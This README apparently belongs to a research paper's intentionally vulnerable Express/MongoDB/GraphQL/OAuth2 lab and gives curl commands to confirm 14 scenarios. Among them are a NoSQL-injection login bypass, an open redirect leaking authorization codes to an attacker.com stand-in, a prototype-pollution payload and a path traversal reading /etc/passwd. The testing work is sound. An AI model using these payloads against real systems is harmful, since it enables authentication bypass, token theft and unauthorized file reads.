# Vulnerable Demo App — Manual Verification of the 14 Generated Scenarios

Mirrors the stack from Section 3.5 of the paper: Node.js 20 (Express.js) +
MongoDB 7.0 (Mongoose) + GraphQL (Apollo Server) + a simplified OAuth2
Authorization Code Flow. Every vulnerability is intentional and mapped to a
CWE from Table 1 / Block 3 of the paper. **Run locally only — never expose
this to the internet.**

## 1. Run it

```bash
docker compose up --build -d
docker compose exec app node seed.js   # inserts 3 demo users into MongoDB
```

GraphQL endpoint: `http://localhost:4000/graphql`
OAuth2 mock:      `http://localhost:4000/oauth/authorize`
Path traversal:   `http://localhost:4000/files?name=<path>`

## 2. Per-scenario manual tests

Run each command, compare against "Expected if vulnerable" / "Expected if not",
and record TP (confirmed as generated) or FP (not reproducible / already
mitigated) in the tracking table at the bottom.

### CWE-943 — NoSQL Injection via Mongoose (`login` query)
```bash
curl -s http://localhost:4000/graphql -H 'Content-Type: application/json' -d '{
  "query": "query($f: LoginFilter!) { login(filter: $f) { id email role } }",
  "variables": { "f": { "email": { "$gt": "" }, "password": { "$gt": "" } } }
}'
```
fixed
curl -s http://localhost:4000/graphql -H 'Content-Type: application/json' -d '{
  "query": "query($f: String!) { login(filter: $f) { id email role } }",
  "variables": { "f": "{\"email\":{\"$gt\":\"\"},\"password\":{\"$gt\":\"\"}}" }
}'

Expected if vulnerable: returns the first user in the collection (auth bypass)
without a valid password.

### CWE-200 — GraphQL Schema Introspection
```bash
curl -s http://localhost:4000/graphql -H 'Content-Type: application/json' -d '{
  "query": "{ __schema { types { name fields { name } } } }"
}'
```
Expected if vulnerable: full schema returned, including the sensitive `ssn`
field on `User`, without authentication.

### CWE-400 — GraphQL Depth / Batch DoS
```bash
curl -s http://localhost:4000/graphql -H 'Content-Type: application/json' -d '{
  "query": "{ user(id: \"<id>\") { friends { friends { friends { friends { friends { id } } } } } } }"
}'
```
Expected if vulnerable: query executes without a maxDepth/maxComplexity
rejection; measure response time as nesting increases.

### CWE-601 — OAuth2 Open Redirect
```bash
curl -sI "http://localhost:4000/oauth/authorize?redirect_uri=https://legit.com.attacker.com/cb&state=abc&user_id=demo-user-1"
```
Expected if vulnerable: `Location` header redirects to the attacker domain
with a valid authorization `code` attached.

### CWE-352 — CSRF via unvalidated `state`
Repeat the above with `state` omitted or set to an arbitrary value never
issued by the server; expected if vulnerable: request still succeeds (no
server-side state comparison).

### CWE-287 — Authorization Code Reuse
```bash
CODE=$(curl -s "http://localhost:4000/oauth/authorize?redirect_uri=http://localhost:4000/cb&state=x" -o /dev/null -w '%{redirect_url}' | grep -oP 'code=\K[^&]+')
curl -s -X POST http://localhost:4000/oauth/token -H 'Content-Type: application/json' -d "{\"code\":\"$CODE\"}"
curl -s -X POST http://localhost:4000/oauth/token -H 'Content-Type: application/json' -d "{\"code\":\"$CODE\"}"
```
Expected if vulnerable: the second call also returns a valid access token
(code should have been single-use).

### CWE-1321 — Prototype Pollution via lodash.merge
```bash
curl -s http://localhost:4000/graphql -H 'Content-Type: application/json' -d '{
  "query": "mutation($id: ID!, $p: String!) { updateProfile(id: $id, patch: $p) { id } }",
  "variables": { "id": "<user-id>", "patch": "{\"__proto__\":{\"isAdmin\":true}}" }
}'
```
Then in a Node REPL attached to the running container:
```bash
docker compose exec app node -e "console.log({}.isAdmin)"
```
Expected if vulnerable: prints `true` — the global `Object.prototype` was
polluted.

### CWE-1104 — Vulnerable Dependency
```bash
docker compose exec app npm audit
```
Expected if vulnerable: `lodash.merge@4.6.2` flagged with a known prototype
pollution advisory.

### CWE-16 — Missing Security Headers
```bash
curl -sI http://localhost:4000/graphql
```
Expected if vulnerable: no `Content-Security-Policy`, `X-Frame-Options`, or
`Strict-Transport-Security` headers; `Server` / framework fingerprint may be
present. (In the full paper example this check targets the Apache reverse
proxy in front of the app — if you stand up an Apache/nginx layer with a
default config, repeat the check against port 80/443 instead.)

### CWE-22 — Path Traversal
```bash
curl -s "http://localhost:4000/files?name=../../../etc/passwd"
```
Expected if vulnerable: contents of `/etc/passwd` (or another out-of-scope
file) returned instead of a 404.

## 3. TP/FP tracking template

Copy this table into the paper draft (Section 3.6 / Discussion) once filled in:

| # | Scenario (CWE) | Result | Notes |
|---|---|---|---|
| 1 | CWE-943 NoSQL Injection | TP / FP | |
| 2 | CWE-943 `$where` variant | TP / FP | |
| 3 | CWE-200 Schema introspection | TP / FP | |
| 4 | CWE-400 Depth attack | TP / FP | |
| 5 | CWE-400 Batch DoS | TP / FP | |
| 6 | CWE-601 Open redirect | TP / FP | |
| 7 | CWE-352 CSRF (state) | TP / FP | |
| 8 | CWE-287 Code reuse | TP / FP | |
| 9 | CWE-1321 Prototype pollution | TP / FP | |
| 10 | CWE-16 Missing headers | TP / FP | |
| 11 | CWE-16 Server fingerprint | TP / FP | |
| 12 | CWE-22 Path traversal | TP / FP | |
| 13 | CWE-1104 Vulnerable dependency | TP / FP | |
| 14 | (add the remaining scenario from your full T set) | TP / FP | |

Precision = (number of TP) / 14.

## 4. Notes

- This app is deliberately insecure. Every "bug" above is the intended
  behavior for verification purposes, not an accident.
- Adjust scenario 14 to match whichever specific sub-scenario from your
  paper's full T set (Block 3) isn't yet covered above (the paper text
  visible in this session showed CWE-943, CWE-400, CWE-601, CWE-1321, and
  CWE-16 in full detail plus CWE-200 as a vulnerability class — add the
  exact remaining wording from your manuscript if a 6th/7th/8th class has
  a distinct scenario not shown here).
